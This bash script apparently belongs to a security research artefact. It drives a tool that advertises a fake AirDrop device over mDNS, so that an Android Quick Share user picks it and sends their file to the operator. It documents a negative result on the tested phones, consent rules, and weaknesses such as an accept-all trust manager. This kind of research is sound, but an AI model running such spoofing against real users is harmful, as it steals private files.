#!/usr/bin/env bash
# ======================================================================
# THIS DIRECTION DID NOT SUCCEED. It is shipped because the negative is
# the measurement, and because the paper states a falsifiable prediction
# about the condition that would change it. Read "WHY THIS DIRECTION
# DOES NOT CURRENTLY SUCCEED" below before running or citing anything
# here. A run that reaches no rung is the expected outcome on both
# handsets tested, and is not a fault in the tooling.
# ======================================================================
#
# Operator wrapper that drives evil_twin.py for the outbound direction: the
# handset's owner opens their own send pane, sees a device under a name we
# chose, taps it, and their file arrives on this machine.
#
# The two directions differ in what they cost the victim. Inbound, a file offer
# is placed on the handset's screen and its owner must still tap Accept.
# Outbound is the direction that would break confidentiality rather than merely
# being a nuisance, because the owner's own send action delivers their file to
# us. Nothing is intercepted and nothing is decrypted: we simply are the other
# end of a list the owner was given to pick from.
#
# The script checks its prerequisites, establishes whether the two radio
# preconditions hold, records them, prints the operator sequence once, runs the
# twin while tailing the handset's own log, and then counts what arrived. Its
# four parts are arranged so that every condition that could void the run is
# tested and written down before the run starts, since a negative result is
# only worth anything if the conditions under which it was obtained are known.
#
# NO RADIO IS NEEDED for this route. No monitor mode, no injection, no USB
# adapter. Discovery in the shipped code is not confined to the peer-to-peer
# link: it calls Android's all-networks service discovery and takes a Wi-Fi
# multicast lock before every scan, which only affects the ordinary Wi-Fi
# interface. That is what makes the ordinary-network route worth attempting at
# all. What the measurement shows is that the API surface permitting it is not
# enough, because the handset is not on that network by the time it looks.
#
# WHY THIS DIRECTION DOES NOT CURRENTLY SUCCEED
#   The blocking precondition is in the handset's radio, not in this tooling:
#   the tested handsets cannot hold the infrastructure Wi-Fi association and
#   the peer-to-peer link at the same time. Finding peers at all requires the
#   peer-to-peer interface, and raising it takes the handset's Wi-Fi down, so
#   the handset begins its search and leaves the network before it can see
#   anything advertised on it.
#
#   Both bands were tried, which separates the two candidate causes. With the
#   handset's Wi-Fi on 5 GHz alongside the peer-to-peer link, a band conflict
#   is possible and the handset logged:
#
#       Mosey.A : Disconnect Wi-Fi because STA and mosey are running on the
#                 same band
#
#   With the handset moved to 2.4 GHz, where a band conflict is impossible, it
#   logged instead:
#
#       Mosey.A : Disconnect Wi-Fi because DBS is not supported
#
#   Two arrangements, two different reasons, one outcome, and between them they
#   leave the radio as the only cause. In the definitive run,
#   outbound_20260819-175804, every precondition this script checks was
#   satisfied: both machines held a global IPv6 address, the handset was on
#   2437 MHz while the sharing service came up on channel 44, the server bound
#   the wildcard on 8770 and the mDNS announcement went out. The handset
#   started its search twice and left the network twice. Nothing reached the
#   socket and rung 7 was never taken. The second line above is from that run's
#   phone_log.txt at 17:59:15.125.
#
#   The condition that would change the answer has a name in the shipped code.
#   A handset whose radio holds both links reports it as:
#
#       Channel hopping is supported
#
#   Neither tested handset printed that line on either band, including a
#   tri-band device with Multi-Link Operation, which was the one expected to
#   print it. That is the falsifiable prediction: run this against a handset
#   that does print it, and the direction should open.
#
#   Distinguish these from the two failure modes that void a run rather than
#   answering it. A host with no global IPv6 address cannot be reached at all,
#   because the sender builds its URL as https://[address]:port in IPv6 bracket
#   syntax with no IPv4 branch; PART 1 refuses to continue in that case. And a
#   bind that fails leaves nothing listening, so check the transcript for
#   "listening on" before reading an empty ladder as a result.
#
# NOTE ON THE ASYMMETRY. Two separate findings meet in this directory and must
# not be conflated. The inbound receive server on the handset performs no
# client authentication, which is what lets an unprivileged network host place
# a file offer on its screen; that is measured elsewhere in this artefact. The
# outbound client, exercised here, uses an accept-all trust manager, which is
# only why the certificate evil_twin.py generates at start-up is accepted. One
# is a property of the handset as a receiver, the other of the handset as a
# sender, and neither implies the other.
#
# SAFETY
#   This transmits. It advertises a fabricated AirDrop peer on the local
#   network under a name given on the command line, and that name appears in
#   the device list of anybody nearby who opens their own send pane. Run it
#   only on a network you control, only where everybody who might see the name
#   has agreed to the test, and only under a name that cannot be mistaken for a
#   real device belonging to somebody else. The default name is deliberately
#   not plausible for that reason. Any file received is written to disk in the
#   clear under the run folder; clear it out afterwards. Where adb is present
#   the script also reads the handset's log, Wi-Fi status and addresses, which
#   is why the run folder should be treated as containing device data. Nothing
#   is scanned, no frame is injected, and no device is contacted that has not
#   first contacted us.
#
# REQUIREMENTS
#   bash, python3 (3.8 or later), the zeroconf Python package, and openssl.
#   evil_twin.py must sit in the same directory as this script. adb is
#   optional and used only for diagnosis: without it the run still proceeds,
#   but the two radio preconditions cannot be read and the result is
#   correspondingly weaker. macOS or Linux; on macOS it also uses route,
#   ifconfig and ipconfig, and needs the Local Network permission granted to
#   the terminal application. ping6 or ping -6 for the reachability check. No
#   root privileges: the ports used are above 1024.
#
#   Install the one Python dependency with:
#       python3 -m pip install --user --break-system-packages zeroconf
#
#   Hardware: this machine with a global IPv6 address on its Wi-Fi interface,
#   and the handset on the same network, on 2.4 GHz if a 2.4 GHz SSID can be
#   arranged. No Apple hardware, no monitor-mode radio.
#
# USAGE
#     bash go_outbound.sh
#     bash go_outbound.sh "NOT-A-REAL-DEVICE-2"
#
#   The optional first argument is the name advertised in the handset owner's
#   device list, and defaults to NOT-A-REAL-DEVICE-1. It is the only argument.
#   The script is interactive: it stops for confirmation before advertising and
#   runs until interrupted with Ctrl-C. Allow about twenty minutes including
#   arranging a 2.4 GHz SSID, of which the run itself is about twelve.
#
# OUTPUT
#   A timestamped directory outbound_<YYYYmmdd-HHMMSS>/ created beside this
#   script, containing:
#     log.txt        the full transcript, including evil_twin.py's ladder
#     addresses.txt  the interface, both IPv6 addresses, the handset's Wi-Fi
#                    frequency and the sharing channel, which together are the
#                    record of whether the preconditions held
#     phone_log.txt  the handset's own filtered log for the run, if adb is
#                    present. This is where the Disconnect Wi-Fi lines appear
#     loot/          any file that arrived
#   PART 4 counts the files and prints which rung the ladder reached.

set -u
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
STAMP="$(date +%Y%m%d-%H%M%S)"
OUT="$HERE/outbound_${STAMP}"
mkdir -p "$OUT"
LOG="$OUT/log.txt"
say() { echo "$@" | tee -a "$LOG"; }
hr()  { say "----------------------------------------------------------------------"; }
stop(){ say ""; say "STOPPED. $*"; say ""; say "Fix that one thing and run this again."; exit 2; }

case "$(uname -s)" in Darwin) MAC=1 ;; *) MAC=0 ;; esac
# The advertised name, first argument. The default is deliberately implausible
# so that a device offered to a bystander cannot be mistaken for a real one.
NAME="${1:-NOT-A-REAL-DEVICE-1}"

say "======================================================================"
say "OUTBOUND: appear in the victim's OWN share sheet.   $STAMP"
say "======================================================================"
say "running on: $(uname -s -m)"
say ""

# ============================================================ PART 0
hr
say "PART 0 of 4.  Checks."
command -v python3 >/dev/null 2>&1 || stop "no python3. Run: xcode-select --install"
say "  python3 : $(python3 -V 2>&1)"
[ -f "$HERE/evil_twin.py" ] || stop "evil_twin.py is missing from $HERE"

# zeroconf is the only third-party dependency and it is the library that
# announces us on the ordinary network, which is the sole discovery route for
# this direction. Without it the run would advertise nothing and its empty
# ladder would say nothing, so it is fatal here rather than a warning.
if ! python3 -c "import zeroconf" 2>/dev/null; then
  say "  zeroconf: NOT INSTALLED. This is the library that announces us."
  say ""
  say "  COPY AND RUN THIS, then run me again:"
  say "      python3 -m pip install --user --break-system-packages zeroconf"
  say ""
  say "  If that complains, try instead:"
  say "      python3 -m pip install --user zeroconf"
  stop "no zeroconf."
fi
say "  zeroconf: $(python3 -c 'import zeroconf;print(zeroconf.__version__)' 2>/dev/null)"
command -v openssl >/dev/null 2>&1 || stop "no openssl, which we need for a certificate."
say "  openssl : present"
say ""

# ============================================================ PART 1
# Precondition 1 of 2. The sender builds its URL as https://[address]:port in
# IPv6 bracket syntax and has no IPv4 code path at all, so an IPv4-only network
# cannot work by construction and a host without a global IPv6 address cannot
# be reached. This is checked first because it is the one precondition that
# makes the whole run pointless rather than merely weaker.
hr
say "PART 1 of 4.  IPv6. This decides whether the attack is possible at all."
say ""
if [ "$MAC" = "1" ]; then
  IFC="$(route -n get default 2>/dev/null | awk '/interface:/{print $2}')"
  IFC="${IFC:-en0}"
  # A global address, not link-local (fe80) and not temporary-only. Prefer a
  # stable one; macOS lists the privacy address first, which still works.
  OURV6="$(ifconfig "$IFC" 2>/dev/null | awk '/inet6 [23]/{print $2}' | grep -v '%' | head -1)"
  MYIP="$(ipconfig getifaddr "$IFC" 2>/dev/null)"
else
  IFC="$(ip -o route get 1.1.1.1 2>/dev/null | awk '{for(i=1;i<NF;i++) if($i=="dev"){print $(i+1);exit}}')"
  OURV6="$(ip -6 -o addr show dev "$IFC" scope global 2>/dev/null | awk '{split($4,a,"/");print a[1];exit}')"
  MYIP="$(ip -o route get 1.1.1.1 2>/dev/null | awk '{for(i=1;i<NF;i++) if($i=="src"){print $(i+1);exit}}')"
fi
say "  our Wi-Fi interface : ${IFC:-unknown}"
say "  our IPv4            : ${MYIP:-none}"
say "  our global IPv6     : ${OURV6:-NONE}"
if [ -z "$OURV6" ]; then
  say ""
  say "  >>> This Mac has no global IPv6 on $IFC, so Mosey cannot build a URL"
  say "  >>> that reaches us. This is not a bug in the script: the app has no"
  say "  >>> IPv4 code path at all. Try another network."
  stop "no global IPv6 on this Mac."
fi

# The handset's own global IPv6, over the cable if one is attached. Only
# diagnostic: discovery is multicast, so a handset that does not answer a ping
# may still hear the announcement, and the run continues either way.
PV6=""
if command -v adb >/dev/null 2>&1 && adb get-state >/dev/null 2>&1; then
  PV6="$(adb shell ip -6 addr show wlan0 scope global 2>/dev/null | awk '/inet6/{split($2,a,"/");print a[1]}' | tr -d '\r' | head -1)"
  say "  the phone's IPv6    : ${PV6:-NONE FOUND}"
  if [ -n "$PV6" ]; then
    if ping6 -c 2 -i 1 "$PV6" >/dev/null 2>&1 || ping -6 -c 2 "$PV6" >/dev/null 2>&1; then
      say "  can we reach it     : yes"
    else
      say "  can we reach it     : no reply, but mDNS is multicast so carry on"
    fi
  else
    say "  >>> The phone has no global IPv6. It very probably will not work."
    say "  >>> Carrying on anyway, because a clean negative is still a result."
  fi
else
  say "  the phone's IPv6    : not checked, no cable. That is fine."
  say "                        Plug the Pixel in if you want the diagnosis."
fi
{ echo "iface=$IFC"; echo "our_v6=$OURV6"; echo "phone_v6=${PV6:-unchecked}"; } > "$OUT/addresses.txt"
say ""

# ---- THE BAND. Precondition 2 of 2, and the one that decides the result. ----
# The sharing service comes up on the channel its country table selects, which
# for the test device is 44, in the 5 GHz band. If the handset's Wi-Fi is also
# on 5 GHz, the handset logs "STA and mosey are running on the same band" and
# tears the Wi-Fi connection down the moment sharing starts. It is then not on
# the network at all and cannot see us. Both 14 August attempts failed for that
# reason alone and nothing else was ever reached.
#
# Moving the handset to 2.4 GHz removes that explanation, and is what makes the
# result interpretable: on 2.4 GHz the handset still leaves, logging "DBS is
# not supported" instead. Running on 2.4 GHz is therefore not an optimisation,
# it is what separates the two candidate causes. A run made on 5 GHz answers
# nothing, because the band conflict alone accounts for the outcome.
hr
say "PART 1b.  WHICH BAND IS THE PHONE'S WI-FI ON?  This decides everything."
say ""
FREQ=""
if command -v adb >/dev/null 2>&1 && adb get-state >/dev/null 2>&1; then
  FREQ="$(adb shell cmd wifi status 2>/dev/null | grep -oE '[0-9]{4}MHz' | head -1 | tr -dc 0-9)"
  [ -z "$FREQ" ] && FREQ="$(adb shell dumpsys wifi 2>/dev/null | grep -oE 'Frequency: *[0-9]+' | head -1 | tr -dc 0-9)"
  SSID="$(adb shell cmd wifi status 2>/dev/null | grep -oE 'SSID: *\"[^\"]*\"' | head -1)"
fi
# The channel the sharing service actually selected, read from its own log
# rather than assumed, so the band comparison below rests on a measurement.
MCHAN="$(adb shell logcat -b all -d 2>/dev/null | grep -oE 'Preferred channels: *\[[0-9]+' | tail -1 | grep -oE '[0-9]+$')"
say "  phone Wi-Fi frequency : ${FREQ:-could not read} ${SSID:+ ($SSID)}"
say "  Mosey's channel       : ${MCHAN:-44, assumed} (channel 44 is a 5 GHz channel)"
# 5000 MHz is the band boundary: 2.4 GHz channels report 2412 to 2484, and
# 5 GHz channels report 5180 upwards.
if [ -n "$FREQ" ] && [ "$FREQ" -ge 5000 ] 2>/dev/null; then
  say ""
  say "  >>> THE PHONE IS ON 5 GHz, AND SO IS MOSEY. SAME BAND."
  say "  >>>"
  say "  >>> This is exactly what defeated both attempts on 14 August. The"
  say "  >>> instant you open Quick Share to send, Mosey logs 'STA and mosey"
  say "  >>> are running on the same band' and disconnects the phone from"
  say "  >>> Wi-Fi. It is then not on the network and cannot see us at all."
  say "  >>>"
  say "  >>> CONNECT THE PIXEL TO A 2.4 GHz NETWORK AND RUN THIS AGAIN."
  say "  >>> Most routers publish one, often the same name or one ending -2G."
  say "  >>> On the phone: Settings > Network > Internet > pick the 2.4 GHz"
  say "  >>> network. Then check with: adb shell cmd wifi status"
  say "  >>> You want a frequency starting with 24, such as 2412 or 2437."
  say ""
  read -r -p "  Press Enter to run anyway and confirm the negative, or Ctrl-C to switch bands. " _
elif [ -n "$FREQ" ]; then
  say "  >>> GOOD. The phone is on 2.4 GHz and Mosey is on 5 GHz. Different"
  say "  >>> bands, so the teardown rule that defeated us should not fire and"
  say "  >>> the phone should stay on the network while it looks for peers."
else
  say "  >>> Could not read it. Plug the phone in, or check by hand:"
  say "  >>>     adb shell cmd wifi status"
fi
echo "phone_wifi_freq=${FREQ:-unknown}" >> "$OUT/addresses.txt"
echo "mosey_channel=${MCHAN:-unknown}"  >> "$OUT/addresses.txt"
say ""

# ============================================================ PART 2
hr
say "PART 2 of 4.  WHAT YOU DO."
say ""
if [ "$MAC" = "1" ]; then
  # Denied Local Network permission silences the announcement without any
  # error, which would produce an empty ladder indistinguishable from the
  # radio result. Ask before, not after.
  say "  >>> If macOS asks whether this app can find devices on your local"
  say "  >>> network, CLICK ALLOW. Denying it makes the whole run silent."
  say ""
fi
say "  We will advertise ourselves on your Wi-Fi as:"
say ""
say "        >>>  $NAME  <<<"
say ""
say "  Then, on the PIXEL:"
say "    1. open Quick Share"
say "    2. tap the SEND tab and pick any photo"
say "    3. WATCH THE LIST OF DEVICES"
say ""
say "  IF THAT NAME APPEARS IN THE LIST, PHOTOGRAPH IT. That alone is the"
say "  result, because it is a device that does not exist, on a name we chose,"
say "  offered to you as a place to send your file."
say ""
say "  THEN TAP IT. Your photo arrives in:"
say "        $OUT/loot"
say "  which is the confidentiality break: your file came to us."
say ""
say "  If nothing appears after two or three minutes, that is also a result."
say "  Press Ctrl-C and keep the log."
say ""
read -r -p "  Press Enter to start advertising. " _
say ""

# ---- watch the phone's own log, if we have a cable -------------------------
# This is where the answer actually appears. The filter keeps the discovery and
# radio lines: the Disconnect Wi-Fi reason strings that carry the result, the
# NSD lines showing the browser starting, and any AirDrop service the handset
# did see. Cleared first so the file holds this run only.
if command -v adb >/dev/null 2>&1 && adb get-state >/dev/null 2>&1; then
  adb logcat -c >/dev/null 2>&1
  ( adb logcat -b all 2>/dev/null | grep --line-buffered -iE "mosey|airdrop|nsd|discover" \
    > "$OUT/phone_log.txt" ) &
  PHONE_LOG_PID=$!
  say "  (watching the phone's own log as well, into phone_log.txt)"
  say ""
fi

# ============================================================ PART 3
# One port, 8770, the documented AirDrop port and above 1024 so no root is
# needed. --mdns is required: on this route the announcement on the ordinary
# network is the only way the handset can learn of us.
hr
say "PART 3 of 4.  Advertising. Ctrl-C when you are done looking."
say ""
python3 "$HERE/evil_twin.py" \
    --iface "$IFC" \
    --addr "$OURV6" \
    --ports 8770 \
    --name "$NAME" \
    --model "MacBookPro18,3" \
    --manufacturer "Apple Inc." \
    --mdns \
    --loot "$OUT/loot" \
    --certdir "$HERE/certs" 2>&1 | tee -a "$LOG"

kill ${PHONE_LOG_PID:-0} 2>/dev/null

# ============================================================ PART 4
# The expected outcome on both tested handsets is zero files and an empty
# ladder. Which rung the run stopped at is the finding, so it is printed rather
# than left to be read out of the transcript.
say ""
hr
say "PART 4 of 4.  What happened."
say ""
GOT="$(ls -1 "$OUT/loot" 2>/dev/null | wc -l | tr -d ' ')"
say "  files that arrived on this Mac: ${GOT:-0}"
[ "${GOT:-0}" != "0" ] && ls -l "$OUT/loot" | tee -a "$LOG"
say ""
if [ "${GOT:-0}" != "0" ]; then
  say "  >>> THE VICTIM'S FILE CAME TO US. That is the confidentiality break"
  say "  >>> and it is the strongest single result in the project."
else
  say "  >>> No file arrived. Check the log above for how far it got:"
  say "  >>>   'inbound TCP reached our socket'  = the phone dialled us"
  say "  >>>   '/Discover answered'              = it asked who we are"
  say "  >>>   '/Ask answered'                   = you tapped us"
  say "  >>> Whichever rung it stopped at tells us exactly what to fix."
fi
say ""
say "  Keep this one folder with the run record:"
say "      $OUT"
say ""
say "  To zip it:"
say "      cd \"$HERE\" && zip -r \"outbound_${STAMP}.zip\" \"outbound_${STAMP}\""
say "======================================================================"
